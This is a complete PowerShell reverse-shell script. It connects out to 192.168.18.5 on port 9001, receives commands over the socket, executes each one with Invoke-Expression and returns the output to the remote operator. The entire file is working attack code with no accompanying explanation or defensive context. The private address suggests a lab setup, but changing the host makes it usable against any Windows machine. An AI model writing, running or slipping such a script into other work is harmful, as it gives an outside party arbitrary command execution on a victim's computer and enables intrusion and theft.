$client = New-Object System.Net.Sockets.TCPClient("192.168.18.5", 9001)
$stream = $client.GetStream()
$writer = New-Object System.IO.StreamWriter($stream)
$reader = New-Object System.IO.StreamReader($stream)
$writer.AutoFlush = $true

# Send initial message
$writer.WriteLine("Connected to PowerShell reverse shell")

while ($client.Connected) {
    $cmd = $reader.ReadLine()
    if ($cmd -eq "exit") { break }

    try {
        # Capture output and explicitly convert objects to strings
        $output = Invoke-Expression $cmd 2>&1 | Out-String
        $writer.WriteLine($output)
    } catch {
        $writer.WriteLine("Error: $_")
    }
}

$client.Close()